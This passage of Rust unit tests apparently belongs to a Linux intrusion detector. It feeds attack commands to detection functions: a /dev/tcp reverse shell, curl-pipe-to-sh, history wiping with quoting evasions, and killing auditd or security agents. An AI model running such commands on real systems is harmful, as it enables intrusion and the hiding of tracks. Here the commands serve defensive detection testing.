        // purple-team web set 05.12.2026 (Atomic Red Team as www-data)
        for c in ["cat /etc/passwd", "grep 'x:0:' /etc/passwd", "ip route", "id", "whoami", "ss -tlnp", "/usr/bin/getent passwd"] {
            assert!(recon_verb(c).is_some_and(|v| strong_recon(&v)), "{c}");
        }
        for c in ["uname -a", "hostname", "ps aux", "cat /etc/os-release", "nproc"] {
            assert!(!recon_verb(c).is_some_and(|v| strong_recon(&v)), "weak alone: {c}");
        }
        assert!(wipe_or_encrypt("shred -u /tmp/victim-shred.txt").is_some());
        assert!(wipe_or_encrypt("ccencrypt -T -K passwd /tmp/victim-files/a").is_some());
        assert!(wipe_or_encrypt("openssl enc -aes-256-cbc -in a -out a.enc").is_some());
        assert!(wipe_or_encrypt("gpg --symmetric x").is_some() && wipe_or_encrypt("zip -P secret a.zip a").is_some());
        assert!(wipe_or_encrypt("7z a -psecret a.7z a").is_some());
        // everyday tools of web applications
        for c in ["openssl x509 -in cert.pem -noout -dates", "gpg --verify x.sig", "zip -r backup.zip wp-content", "7z a b.7z c", "rm -f /tmp/x"] {
            assert!(wipe_or_encrypt(c).is_none(), "{c}");
        }
    }

    #[test]
    fn recon_verbs_and_burst() {
        assert_eq!(recon_verb("uname -a").as_deref(), Some("uname"));
        assert_eq!(recon_verb("/usr/bin/cat /etc/passwd").as_deref(), Some("read:/etc/passwd"));
        assert_eq!(recon_verb("ip a").as_deref(), Some("ip-address"));
        assert_eq!(recon_verb("systemctl --type=service").as_deref(), Some("systemctl-list"));
        assert!(recon_verb("env FOO=1 make").is_none() && recon_verb("cat /var/log/syslog").is_none() && recon_verb("ls -la").is_none());
        let mut r = Recon::new(Duration::from_secs(120));
        let t = Instant::now();
        for v in ["id", "uname", "id", "ps", "ss", "w"] {
            assert!(r.note(7, v.into(), 6, true, t).is_none(), "duplicates count once");
        }
        assert_eq!(r.note(7, "read:/etc/passwd".into(), 6, true, t).map(|v| v.len()), Some(6));
        assert!(r.note(7, "lsmod".into(), 6, true, t).is_none(), "reset after a report");
        // old entries fall out of the window; sessions are separate
        let mut r = Recon::new(Duration::from_secs(120));
        for v in ["id", "uname", "ps", "ss", "w"] {
            r.note(1, v.into(), 6, true, t);
        }
        assert!(r.note(2, "lsmod".into(), 6, true, t).is_none());
        assert!(r.note(1, "lsmod".into(), 6, true, t + Duration::from_secs(200)).is_none());
        assert!(routine_recon(&["uname".into(), "50-landscape-sy".into()]) && !routine_recon(&["uname".into(), "bash".into()]));
    }

    #[test]
    fn recon_variants_and_weights() {
        for (c, v) in [("ip neighbour show", "ip-neighbour"), ("ip neigh", "ip-neighbour"), ("ip n", "ip-neighbour"), ("ip -br addr", "ip-address"),
            ("localectl status", "localectl"), ("cat /sys/class/dmi/id/sys_vendor", "read:dmi"), ("cat /etc/os-release", "read:/etc/os-release"),
            ("cat /etc/redhat-release", "read:release"), ("cat /etc/mtab", "read:/etc/mtab"), ("ls -ld /etc/rc2.d", "ls-init"), ("ls -l /etc/init.d", "ls-init"),
            ("find /lib/modules/6.8.0/kernel/drivers -name *.ko*", "find-modules")] {
            assert_eq!(recon_verb(c).as_deref(), Some(v), "{c}");
        }
        assert!(recon_verb("ip netns exec x true").is_none() && recon_verb("ls /etc/nginx").is_none() && recon_verb("find /lib/modules -name x").is_none());
        // VM and privilege discovery count twice (non-web sessions); the threshold itself stays 6
        let t = Instant::now();
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note(3, "dmidecode".into(), 6, true, t).is_none());
        assert!(r.note(3, "read:dmi".into(), 6, true, t).is_none());
        assert!(r.note(3, "uname".into(), 6, true, t).is_none());
        assert_eq!(r.note(3, "sudo-l".into(), 6, true, t).map(|v| v.len()), Some(4), "2+2+1+2 = 7");
        // unweighted (web context keeps its own low threshold, no double weight)
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note(4, "sudo-l".into(), 2, false, t).is_none());
        // ordinary admin checks stay below the threshold
        let mut r = Recon::new(Duration::from_secs(120));
        for v in ["uname", "lscpu", "lsblk", "read:/etc/os-release"] {
            assert!(r.note(5, v.into(), 6, true, t).is_none(), "{v}");
        }
    }

    #[test]
    fn recon_web_tester_window_sessions_and_disguises() {
        let s = Duration::from_secs;
        let t = Instant::now();
        // window: 2 verbs 119 s apart report, 121 s apart do not (the older verb falls out of the 120 s window)
        let mut r = Recon::new(s(120));
        assert!(r.note_web(-1, "uname".into(), t).is_none());
        assert!(r.note_web(-1, "id".into(), t + s(119)).is_some(), "119 s");
        let mut r = Recon::new(s(120));
        assert!(r.note_web(-1, "uname".into(), t).is_none());
        assert!(r.note_web(-1, "id".into(), t + s(121)).is_none(), "121 s");
        // the attack verb alone, later on, plus a harmless one again inside the window reports (id stays 'seen')
        assert!(r.note_web(-1, "hostname".into(), t + s(122)).is_some());
        // sessions are separate: uname in one session, id in another never report
        let mut r = Recon::new(s(120));
        assert!(r.note_web(-1_000_001, "uname".into(), t).is_none());
        assert!(r.note_web(-1_000_002, "id".into(), t).is_none());
        assert!(r.note_web(-1_000_003, "lsb_release".into(), t).is_none());
        // harmless verbs never accumulate to a report, however many and however often
        let mut r = Recon::new(s(120));
        for i in 0..50 {
            for v in ["uname", "lsb_release", "hostname", "hostnamectl", "lscpu", "lsblk", "nproc", "timedatectl", "locale", "read:/etc/os-release"] {
                assert!(r.note_web(-7, v.into(), t + s(i)).is_none(), "{v}");
            }
        }
        // disguises of the command line: absolute path, env prefix is a launcher (no verb), upper case is another program
        assert_eq!(recon_verb("/bin/uname -a").as_deref(), Some("uname"));
        assert_eq!(recon_verb("/usr/bin/id").as_deref(), Some("id"));
        assert_eq!(recon_verb("UNAME -a"), None);
        assert_eq!(recon_verb("cat /etc/passwd").as_deref(), Some("read:/etc/passwd"));
        assert_eq!(recon_verb("cat /etc/os-release").as_deref(), Some("read:/etc/os-release"));
        // attack verbs the old rule counted must not be on the harmless list
        for a in ["id", "whoami", "ip-address", "ss", "netstat", "ifconfig", "find-perm", "sudo-l", "read:/etc/passwd", "read:/etc/shadow", "getent", "w", "who", "env",
            "lsmod", "ps", "arp", "route", "crontab-l", "lsof-i", "read:dmi", "dmidecode", "virt-what", "systemd-detect-virt", "last", "groups", "printenv", "read:/etc/hosts"] {
            assert!(!recon_harmless(a), "{a}");
        }
    }

    #[test]
    fn recon_web_harmless_verbs_need_an_attack_verb() {
        let t = Instant::now();
        // evidence case (tenant 14, 0.9.22 F1): uname + lsb_release from a web chain must not report
        let mut r = Recon::new(Duration::from_secs(120));
        for v in ["uname", "lsb_release", "hostname", "lscpu", "read:/etc/os-release", "timedatectl"] {
            assert!(r.note_web(-1, v.into(), t).is_none(), "{v}");
        }
        // ... but one attack verb afterwards completes the burst
        assert_eq!(r.note_web(-1, "whoami".into(), t).map(|v| v.len()), Some(7));
        // `id; uname -a` stays reported
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note_web(-2, "id".into(), t).is_none(), "one verb alone");
        assert!(r.note_web(-2, "uname".into(), t).is_some());
        // two attack verbs
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note_web(-3, "whoami".into(), t).is_none());
        assert!(r.note_web(-3, "read:/etc/passwd".into(), t).is_some());
        // order does not matter, and the window still applies
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note_web(-4, "id".into(), t).is_none());
        assert!(r.note_web(-4, "uname".into(), t + Duration::from_secs(200)).is_none(), "id fell out of the window");
        // find -perm, netstat, ip a count as attack verbs; renamed/odd verbs are not harmless
        for a in ["find-perm", "ss", "netstat", "ifconfig", "ip-address", "read:/etc/shadow", "sudo-l", "ps", "dmidecode"] {
            assert!(!recon_harmless(a), "{a}");
        }
        // verb detection is unchanged: the evidence commands are still recognised
        assert_eq!(recon_verb("lsb_release -a").as_deref(), Some("lsb_release"));
        assert_eq!(recon_verb("uname -a").as_deref(), Some("uname"));
        assert!(recon_harmless("lsb_release") && recon_harmless("uname"));
        // outside the web context the old rule (6 weighted verbs) is untouched
        let mut r = Recon::new(Duration::from_secs(120));
        assert!(r.note(9, "id".into(), 6, true, t).is_none() && r.note(9, "uname".into(), 6, true, t).is_none());
    }

    #[test]
    fn killing_or_vacuuming_logging() {
        for c in ["killall -9 auditd", "pkill rsyslogd", "pkill -f fail2ban-server", "sudo killall -SIGTERM systemd-journald", "kill -9 $(pidof auditd)",
            "sh -c killall -STOP falco", "journalctl --rotate --vacuum-time=1s", "journalctl --vacuum-size=1K"] {
            assert!(impairment(c).is_some(), "{c}");
        }
        // reload/reopen signals from logrotate, other programs, normal journal cleanups
        for c in ["killall -HUP rsyslogd", "pkill -USR1 rsyslogd", "kill -HUP $(pidof rsyslogd)", "systemctl kill -s HUP rsyslog.service",
            "systemctl kill --signal=SIGUSR1 rsyslog.service", "killall nginx", "pkill -f 'php artisan queue:work'", "journalctl --vacuum-time=2weeks",
            "journalctl --vacuum-size=500M", "journalctl --vacuum-time=10s"] {
            assert!(impairment(c).is_none(), "{c}");
        }
    }

    /// A6: the regexes generated from the guard list must catch everything the hand-written ones caught (the old patterns
    /// are kept here as the reference)
    #[test]
    fn generated_patterns_cover_the_old_ones() {
        let old_svc = Regex::new(r"\b(systemctl|service)\s+(\S+\s+)*?(stop|disable|mask|kill)\s+(\S+\s+)*?(auditd|systemd-journald|rsyslog|syslog-ng|syslog|ufw|firewalld|nftables|netfilter-persistent|fail2ban|crowdsec|apparmor|clamav-daemon|clamd|tyrosecd|wazuh-agent|falco|osqueryd)(\.service)?\b").unwrap();
        let old_other = Regex::new(r"\bservice\s+(auditd|rsyslog|ufw|firewalld|fail2ban|apparmor|tyrosecd)\s+stop\b").unwrap();
        let old_kill = Regex::new(r"(?i)(^|[\s;&|(/])((killall|pkill)\s+((-s\s+\S+|--signal[= ]\S+|-\S+)\s+)*|kill\s+((-s\s+\S+|-\S+)\s+)*(\$\(|`)\s*(pidof|pgrep)\s+(-\S+\s+)*)['\x22]?(auditd|rsyslogd|syslog-ng|systemd-journald|journald|fail2ban-server|crowdsec|falco|wazuh\S*|ossec\S*|clamd|osqueryd|auditbeat|filebeat|tyrosecd)\b").unwrap();
        let old_target = Regex::new(r"\b(auditd|systemd-journald|journald|rsyslogd?|syslog-ng|syslog|ufw|firewalld|nftables|netfilter-persistent|fail2ban(-server)?|crowdsec|apparmor|clamav-daemon|clamd|tyrosecd|wazuh\S*|ossec\S*|falco|osqueryd|auditbeat|filebeat)\b").unwrap();
        let names = ["auditd", "systemd-journald", "rsyslog", "syslog-ng", "syslog", "ufw", "firewalld", "nftables", "netfilter-persistent", "fail2ban", "crowdsec",
            "apparmor", "clamav-daemon", "clamd", "clamd@scan", "tyrosecd", "wazuh-agent", "falco", "osqueryd", "auditd.service", "rsyslog.service"];
        let mut corpus: Vec<String> = Vec::new();
        for n in names {
            for v in ["stop", "disable", "mask", "kill", "disable --now", "stop -f", "-q stop", "status", "restart", "is-active", "kill -s HUP", "kill -s KILL", "stop nginx &&", "stop nginx;"] {
                corpus.push(format!("systemctl {v} {n}"));
                corpus.push(format!("sudo /usr/bin/systemctl {v} {n}"));
                corpus.push(format!("sh -c systemctl {v} {n} ; echo"));
                corpus.push(format!("service {n} {v}"));
                corpus.push(format!("service {v} {n}"));
            }
            for k in ["killall", "pkill", "killall -9", "pkill -f", "pkill -HUP", "killall -s TERM", "kill -9 $(pidof", "kill $(pgrep -f", "sudo killall -SIGTERM"] {
                for p in ["auditd", "rsyslogd", "syslog-ng", "systemd-journald", "journald", "fail2ban-server", "crowdsec", "falco", "wazuh-agentd", "wazuh-modulesd", "ossec-hids", "clamd", "osqueryd", "auditbeat", "filebeat", "tyrosecd", "nginx"] {
                    corpus.push(format!("{k} {p}"));
                    corpus.push(format!("{k} '{p}'"));
                }
            }
        }
        corpus.extend(["systemctl stop nginx rsyslog".to_string(), "systemctl stop --now nginx php8.3-fpm auditd".to_string(), "echo hi; systemctl stop ufw".to_string(),
            "systemctl stop nginx && systemctl start ufw".to_string(), "systemctl mask --now syslog.socket".to_string()]);
        // old pattern → new pattern
        let new_svc = |c: &str| [crate::guards::svc_loose(), crate::guards::svc_strict()].iter().any(|r| r.is_match(c));
        let mut n = 0;
        for c in &corpus {
            if old_svc.is_match(c) {
                assert!(new_svc(c), "svc lost: {c}");
                n += 1;
            }
            if old_other.is_match(c) {
                assert!(crate::guards::init_stop().is_match(c), "init lost: {c}");
                n += 1;
            }
            if old_kill.is_match(c) {
                assert!(crate::guards::kill().is_match(c), "kill lost: {c}");
                n += 1;
            }
            // the report key stays identical
            if let Some(o) = old_target.find(c) {
                assert_eq!(crate::guards::target().find(c).map(|m| m.as_str()), Some(o.as_str()), "target changed: {c}");
                n += 1;
            }
        }
        assert!(n > 500, "corpus too small: {n}");
        // and the full result for old stop commands is unchanged where the old pattern matched
        for c in &corpus {
            if old_svc.find(c).is_some_and(|m| !benign_signal(m.as_str())) || old_other.is_match(c) || old_kill.find(c).is_some_and(|m| !benign_signal(m.as_str())) {
                assert!(impairment(c).is_some(), "{c}");
            }
        }
    }

    #[test]
    fn guard_list_new_names() {
        // new guards (A6): stop, disable, mask, kill – including OpenRC and init.d
        for c in ["systemctl stop osqueryd", "systemctl disable --now filebeat", "systemctl mask auditbeat.service", "service falcon-sensor stop", "systemctl stop clamd@scan",
            "systemctl stop tetragon", "systemctl stop wazuh-agent", "pkill -9 osqueryd", "killall tetragon", "systemctl stop nftables", "systemctl stop falcon-sensor",
            "systemctl stop sentinelone", "systemctl stop mdatp", "systemctl disable cbagentd", "systemctl stop ds_agent", "systemctl stop clamav-freshclam",
            "systemctl stop falco-modern-bpf", "systemctl stop elastic-agent", "systemctl stop iptables", "systemctl stop csf lfd", "systemctl stop ossec", "systemctl stop imunify360",
            "rc-service clamd stop", "rc-service fail2ban stop", "/etc/init.d/rsyslog stop", "/etc/init.d/auditd stop", "rc-update del auditd default", "rc-update delete fail2ban default",
            "service filebeat stop", "killall auditbeat", "pkill -f tetragon", "pkill falcond", "killall elastic-agent", "pkill -9 wdavdaemon", "systemctl stop qualys-cloud-agent"] {
            assert!(impairment(c).is_some(), "{c}");
        }
        for c in ["systemctl status filebeat", "systemctl restart auditbeat", "systemctl is-active tetragon", "tail -f /var/log/filebeat/filebeat", "ls /etc/osquery",
            "dpkg -l | grep -E \"falco|tetragon\"", "echo stop falcon", "systemctl stop tor", "systemctl stop nginx", "systemctl start osqueryd", "systemctl enable filebeat",
            "systemctl restart iptables", "systemctl stop myapp && iptables-restore /etc/iptables.rules", "systemctl stop app; csf -r", "service tor stop", "/etc/init.d/tor stop",
            "rc-service nginx stop", "rc-update add auditd default", "rc-update del nginx default", "pkill -HUP filebeat", "killall -USR1 osqueryd", "pkill nginx", "kill -9 $(pidof nginx)",
            "tail -n 20 /var/log/auditbeat/auditbeat.log", "cat /etc/filebeat/filebeat.yml", "grep tetragon /var/log/syslog", "apt install osquery"] {
            assert!(impairment(c).is_none(), "{c}");
        }
        // report key: one per service
        assert_eq!(impairment_target("systemctl stop osqueryd").as_deref(), Some("osqueryd"));
        assert_eq!(impairment_target("systemctl stop falcon-sensor").as_deref(), Some("falcon-sensor"));
        assert_eq!(impairment_target("systemctl stop clamd@scan").as_deref(), Some("clamd"));
        assert_eq!(impairment_target("pkill -f fail2ban-server").as_deref(), Some("fail2ban-server"));
        assert_eq!(impairment_target("systemctl stop wazuh-agent.service").as_deref(), Some("wazuh-agent"));
        assert_ne!(impairment_target("systemctl stop filebeat"), impairment_target("systemctl stop auditbeat"));
        // discovery: the extra tokens count, plumbing does not
        assert!(security_discovery("ps aux | grep -E tetragon|falcon"));
        assert!(security_discovery("pgrep -f ds_agent|freshclam"));
        assert!(!security_discovery("ps aux | grep -E rsyslog|nftables"));
        assert!(!security_discovery("ps aux | grep tetragon"));
    }

    #[test]
    fn traps_any_signal_cleanup_silent() {
        for c in ["bash -c trap 'nohup sh /tmp/x &' EXIT", "sh -c trap \"echo x >> /tmp/log\" DEBUG", "sh -c trap \"nohup sh /opt/x.sh\" SIGINT && kill -SIGINT $$",
            "bash -c trap 'curl -s http://203.0.113.9/a | sh' HUP", "bash -c trap '/dev/shm/.x' USR1", "bash -c trap 'bash -i >& /dev/tcp/203.0.113.9/443 0>&1' TERM",
            "sh -c trap 'python3 -c \"import os\"' INT TERM", "bash -c trap 'sh /var/tmp/p.sh' RETURN", "bash -c trap '(sleep 60; ./x) &' QUIT"] {
            assert!(trap_payload(c), "{c}");
        }
        for c in ["bash -c trap 'rm -f $tmpfile' EXIT", "trap cleanup EXIT", "bash -c trap 'rm -rf /tmp/build.$$' EXIT INT TERM", "sh -c trap 'kill $pid 2>/dev/null' INT TERM",
            "bash -c trap 'echo \"failed at $LINENO\" >> $LOG; exit 1' ERR", "bash -c trap - INT", "bash -c trap '' HUP", "bash -c trap -p",
            "bash -c trap 'rm -f /tmp/a && rm -f /tmp/b' EXIT", "bash -c trap 'exec 2>&-' EXIT", "bash -c cat /etc/trap.conf"] {
            assert!(!trap_payload(c), "{c}");
        }
    }

    #[test]
    fn history_tampering_commands() {
        for c in ["bash -c history -c", "sh -c echo \"\" > $HISTFILE; history -c", "bash -c unset HISTFILE", "bash -c export HISTFILE=/dev/null", "sh -c HISTSIZE=0",
            "bash -c export HISTFILESIZE=0; ls", "bash -c set +o history", "sh -c echo \"\" > ~/.bash_history", "sh -c cat /dev/null > /root/.bash_history",
            "bash -c > /home/anna/.zsh_history", "ln -sf /dev/null /root/.bash_history", "shred -u /root/.bash_history", "truncate -s 0 ~/.bash_history",
            "bash -c history -cw"] {
            assert!(history_tamper(c).is_some(), "{c}");
        }
        for c in ["bash -c history | tail", "bash -c echo ls >> ~/.bash_history", "grep ssh /root/.bash_history", "bash -c export HISTSIZE=10000",
            "bash -c export HISTCONTROL=ignoreboth", "cp /root/.bash_history /backup/", "tail -n 50 /home/anna/.bash_history", "bash -c history 20",
            "bash -c ls 2> /tmp/.bash_history.err"] {
            assert!(history_tamper(c).is_none(), "{c}");
        }
    }

    /// 0.9.19 (real case 16.12.2026): a check that searches the history for `history -c` is no tampering; every way to make the
    /// same text run as a command stays recognised
    #[test]
    fn history_search_pattern_is_no_tampering_but_real_commands_stay() {
        let live = r#"bash -c echo "--- unusual commands in root history..."; grep -nE "curl.*\|wget|history -c|HISTFILE=/dev/null|unset HISTFILE" /root/.bash_history"#;
        assert_eq!(history_tamper(live), None, "the live false positive");
        for c in [r#"grep -E "history -c" /root/.bash_history"#, r#"bash -c grep -n 'unset HISTFILE' /root/.bash_history"#,
            r#"echo "run history -c to clear it""#, r#"fgrep "history -c" /var/log/x"#] {
            assert_eq!(history_tamper(c), None, "{c}");
        }
        // real tampering next to or hidden behind text commands
        for c in [
            r#"bash -c echo "cleaning"; history -c"#,
            r#"bash -c grep -q x /etc/passwd && unset HISTFILE"#,
            r#"echo "x" > "$HISTFILE""#,
            r#"bash -c echo "" > ~/.bash_history"#,
            r#"echo "$(history -c)""#,
            r#"echo `history -c`"#,
            r#"echo $(history -c)"#,
            r#"echo "x"; echo history -c | sh"#,
            r#"echo "x"; echo unset HISTFILE | bash"#,
            r#"bash <(echo history -c)"#,
            r#"eval history -c"#,
            r#"echo history -c | xargs sh -c"#,
            r#"grep x f; HISTSIZE=0"#,
            r#"bash -c history -c"#,
            r#"echo "unterminated; history -c"#,
            // review PoCs: text written into startup files, hidden behind wrappers, other quoting
            r#"bash -c printf "%s\n" "export HISTFILE=/dev/null" >> /root/.bashrc"#,
            r#"bash -c echo "export HISTSIZE=0" >> ~/.bashrc"#,
            r#"printf '%s\n' "export HISTFILE=/dev/null" >> /tmp/notes"#,
            r#"bash -c echo "history -c" | env bash"#,
            r#"echo "history -c" | nohup sh"#,
            r#"echo "history -c" | busybox sh"#,
            r#"echo "history -c" | timeout 5 bash"#,
            r#"bash -c echo "history -c" > /tmp/x; . /tmp/x"#,
            r#"echo "history -c" > /tmp/x; sh /tmp/x"#,
            r#"bash -c echo $'\'' ; history -c ; echo $'\''"#,
            r#"bash -c rg --pre "history -c" x /root"#,
            r#"zgrep "history -c" /var/log/x.gz | sh"#,
            r#"grep "x" f && history -c"#,
            r#"grep "x" f & history -c"#,
            r#"grep -q "x" f || unset HISTFILE"#,
            // review 2: quoting tricks
            r#"bash -c \history -c"#,
            r#"bash -c h""istory -c"#,
            r#"bash -c h''istory -c"#,
            r#"bash -c un""set HISTFILE"#,
        ] {
            assert!(history_tamper(c).is_some(), "{c}");
        }
        assert!(without_quoted_text(r#"grep "a b" f"#).contains("\"\""));
        assert_eq!(without_quoted_text("ls -la"), "ls -la");
    }

    #[test]
    fn admin_session_chain_needs_ssh_and_su_without_web_server() {
        let ch = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert!(admin_session_chain(&ch(&["find", "bash", "su", "bash", "sshd", "systemd"])), "the live case");
        assert!(admin_session_chain(&ch(&["groups", "bash", "sudo", "bash", "sshd"])));
        // no SSH login in the chain, or no user switch: unchanged (high)
        assert!(!admin_session_chain(&ch(&["id", "bash", "su", "cron", "systemd"])));
        assert!(!admin_session_chain(&ch(&["id", "bash", "sshd"])));
        assert!(!admin_session_chain(&ch(&["id", "sh", "su"])));
        // a web server or PHP in the chain: a web request that opened a shell (real web shell) stays high
        assert!(!admin_session_chain(&ch(&["id", "sh", "su", "php-fpm8.2", "sshd"])));
        assert!(!admin_session_chain(&ch(&["id", "sh", "su", "apache2", "sshd"])));
        assert!(!admin_session_chain(&ch(&["id", "bash", "sudo", "nginx", "sshd"])));
        // names that `proc::trusted_chain` could not tie to a system program (`?name`) never count (forged ancestors)
        assert!(!admin_session_chain(&ch(&["id", "bash", "?su", "?sshd"])));
        assert!(!admin_session_chain(&ch(&["id", "bash", "su", "?sshd"])));
        assert!(!admin_session_chain(&ch(&["id", "bash", "?su", "sshd"])));
        // the real chain: interactive shells are `?bash` (no program identity), su and sshd are system programs
        let link = |comm: &str, exe: &str, cmd: &str| crate::proc::Link { comm: comm.into(), exe: exe.into(), cmdline: cmd.into() };
        let sys = |p: &str| p.starts_with("/usr/");
        let real = crate::proc::trusted_names(
            &[link("id", "/usr/bin/id", "id"), link("bash", "/usr/bin/bash", "-bash"), link("su", "/usr/bin/su", "su - www-data"),
              link("bash", "/usr/bin/bash", "-bash"), link("sshd", "/usr/sbin/sshd", "sshd: dev@pts/0")],
            &sys,
        );
        assert_eq!(real, ["id", "?bash", "su", "?bash", "sshd"]);
        assert!(admin_session_chain(&real), "developer session is recognised");
        // forged ancestors named sshd/su in /tmp or a web server in the chain: no
        let fake = crate::proc::trusted_names(
            &[link("id", "/usr/bin/id", "id"), link("sh", "/usr/bin/sh", "sh"), link("su", "/dev/shm/su", "su"), link("sshd", "/dev/shm/sshd", "sshd")],
            &sys,
        );
        assert!(!admin_session_chain(&fake), "{fake:?}");
        let web = crate::proc::trusted_names(
            &[link("id", "/usr/bin/id", "id"), link("sh", "/usr/bin/sh", "sh"), link("su", "/usr/bin/su", "su"), link("php-fpm8.2", "/tmp/x", "php-fpm"),
              link("sshd", "/usr/sbin/sshd", "sshd")],
            &sys,
        );
        assert!(!admin_session_chain(&web), "{web:?}");
        assert!(!admin_session_chain(&ch(&["id", "bash", "su", "sshd", "?apache2"])));
    }

    #[test]
    fn systemd_run_with_timer() {
        let none: Vec<String> = vec![];
        assert_eq!(systemd_run_timer("systemd-run --user --on-calendar=*:0/1 /bin/sh -c 'id > /tmp/x'", &none).map(|x| x.0), Some("high"));
        assert_eq!(systemd_run_timer("sh -c systemd-run --on-active=30 /usr/local/bin/report", &none).map(|x| x.0), Some("medium"));
        assert_eq!(systemd_run_timer("/usr/bin/systemd-run --on-boot=1min /tmp/.u", &none).map(|x| x.0), Some("high"));
        assert!(systemd_run_timer("systemd-run --scope -p MemoryMax=1G make", &none).is_none(), "no timer");
        assert!(systemd_run_timer("systemd-run --unit=backup --wait /usr/local/bin/backup.sh", &none).is_none());
        assert!(systemd_run_timer("systemd-run --user --unit=abc --on-unit-inactive=30s --timer-property=AccuracySec=1s /usr/bin/podman healthcheck run abc", &none).is_none());
        assert!(systemd_run_timer("systemd-run --on-active=5 /bin/true", &["systemd-run".into(), "conmon".into()]).is_none());
        assert!(systemd_run_timer("echo systemd-runner --on-active=5", &none).is_none());
    }

    /// 0.9.13: live false positives of the trial phase – and the attack forms that must stay recognised
    #[test]
    fn trial_phase_false_positives_0913() {
        let ch = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        // security_discovery: state queries of named services (monitoring and deploy scripts in the trial phase)
        for c in ["systemctl is-active auditd fail2ban crowdsec", "systemctl is-active --quiet auditd clamav-daemon", "/usr/bin/systemctl status fail2ban crowdsec --no-pager",
            "systemctl is-enabled clamav-freshclam fail2ban", "systemctl show -p ActiveState auditd fail2ban", "systemctl status fail2ban crowdsec | grep Active"] {
            // monitoring script from cron, a systemd timer/service, or a monitoring agent
            for chain in [ch(&["systemctl", "bash", "sh", "cron", "cron", "systemd"]), ch(&["systemctl", "bash", "systemd"]), ch(&["systemctl", "sh", "run-parts"]),
                ch(&["systemctl", "sh", "check_mk_agent", "xinetd", "systemd"]), ch(&["systemctl", "sh", "zabbix_agent2", "systemd"])] {
                assert!(!security_discovery_in(c, &chain, false), "{c} {chain:?}");
            }
            // review 07.12.2026: interactive, SSH, web or without context – like 0.9.12 (an intruder checking for EDR)
            for chain in [ch(&["systemctl", "bash", "sshd", "sshd", "systemd"]), ch(&["systemctl", "bash", "login", "systemd"]), ch(&["systemctl", "bash", "sudo", "bash", "sshd"]),
                ch(&["systemctl", "bash", "cron", "systemd"]).into_iter().chain(["sshd".to_string()]).collect(), ch(&["systemctl", "bash", "tmux: server", "systemd"]), ch(&[])] {
                assert!(security_discovery_in(c, &chain, false), "{c} {chain:?}");
            }
            assert!(security_discovery_in(c, &ch(&["systemctl", "sh", "php-fpm8.3", "systemd"]), true), "web chain: {c}");
            assert!(security_discovery(c), "no context: {c}");
        }
        let ssh = ch(&["systemctl", "bash", "sshd", "systemd"]);
        assert!(security_discovery_in("systemctl is-active falcon-sensor wazuh-agent crowdsec", &ssh, false));
        assert!(security_discovery_in("systemctl status falcon-sensor wazuh-agent crowdsec", &ch(&["systemctl", "sh", "apache2", "systemd"]), true));
        // (a) no security unit named: exempt everywhere (deploy: restart + is-active of the app)
        for c in ["systemctl is-active tyrosec-app", "systemctl is-active nginx php8.3-fpm mariadb", "systemctl status nginx | grep Active"] {
            assert!(!security_discovery_in(c, &ssh, false), "{c}");
            assert!(!security_discovery_in(c, &ch(&["systemctl", "sh", "php-fpm8.3"]), true), "{c}");
        }
        // an exempt query does not hide a search piped after it
        assert!(security_discovery_in("systemctl is-active nginx | grep -E wazuh|falcon", &ssh, false));
        for c in ["ps aux | grep -E falcon|sentinel|wazuh", "pgrep -f auditd|osquery", "systemctl list-units | grep -E wazuh|falco", "systemctl --type=service | grep -i -E crowdsec|wazuh",
            "systemctl is-active auditd | grep -E wazuh|falcon", "dpkg -l | grep -E clamav|rkhunter", "ls /etc/wazuh /etc/falco", "systemctl status"] {
            assert_eq!(security_discovery(c), c != "systemctl status", "{c}");
        }
        // tmp_script: `php -l` only checks the syntax; running the file is still reported
        assert!(tmp_script(&info("php", "/usr/bin/php8.3", "php -l /tmp/ff_up_1a2b.php"), None).is_none());
        assert!(tmp_script(&info("php8.4", "/usr/bin/php8.4", "php8.4 --syntax-check /tmp/x.php"), None).is_none());
        assert_eq!(tmp_script(&info("php8.4", "/usr/bin/php8.4", "php8.4 /tmp/mk7live.php"), None).as_deref(), Some("/tmp/mk7live.php"));
        assert_eq!(tmp_script(&info("php", "/usr/bin/php8.3", "php -d display_errors=1 -f /tmp/x.php"), None).as_deref(), None, "unchanged: option value taken as script");
        assert_eq!(tmp_script(&info("perl", "/usr/bin/perl", "perl -l /tmp/x.pl"), None).as_deref(), Some("/tmp/x.pl"), "perl -l still runs the script");
        assert_eq!(tmp_script(&info("bash", "/usr/bin/bash", "bash -l /tmp/x.sh"), None).as_deref(), Some("/tmp/x.sh"));
        assert_eq!(tmp_script(&info("php", "/usr/bin/perl", "php -l /tmp/x.pl"), None).as_deref(), Some("/tmp/x.pl"), "link named php to perl");
        assert!(tmp_script(&info("php", "", "php -l /tmp/x.php"), None).is_none(), "no program recorded: the name");
        // sensitive_archive: backup jobs (live: tar into /var/backups from cron) vs. packing for exfiltration
        let cron = ch(&["tar", "sh", "cron"]);
        let ssh = ch(&["tar", "bash", "sshd"]);
        let tar = "tar -czf /var/backups/shop/2026-12-07/config.tar.gz /srv/shop/.env /srv/shop/config";
        assert!(sensitive_archive(tar), "still a secret file in the archive");
        assert!(backup_archive(tar, &cron) && backup_archive(tar, &ssh), "/var/backups is a backup folder");
        assert!(backup_archive("tar czf /srv/backup/etc-2026.tgz /etc/passwd /etc/shadow", &cron));
        assert!(!backup_archive("tar czf /srv/backup/etc-2026.tgz /etc/passwd /etc/shadow", &ssh), "backup-like folder only from cron");
        for c in ["tar czf /tmp/a.tgz /etc/passwd /etc/shadow", "tar -czf /var/www/html/backup/x.tgz /etc/shadow", "zip /tmp/x.zip /var/log/wtmp /var/log/btmp",
            "tar -czf /home/anna/backup/k.tgz /root/.ssh/id_rsa", "tar -cf /var/backups/../../tmp/x.tar /etc/shadow", "tar -czf $OUT/backup.tgz /etc/shadow",
            "zip -r /srv/site/public/backup/a.zip wp-config.php", "python3 -c import tarfile; tarfile.open('/var/backups/x.tgz','w:gz').add('/etc/shadow')"] {
            assert!(!backup_archive(c, &cron), "{c}");
        }
        assert_eq!(archive_target("tar --file=/var/backups/a.tar /etc").as_deref(), Some("/var/backups/a.tar"));
        assert_eq!(archive_target("tar -C / -czf /var/backups/b.tgz etc").as_deref(), Some("/var/backups/b.tgz"));
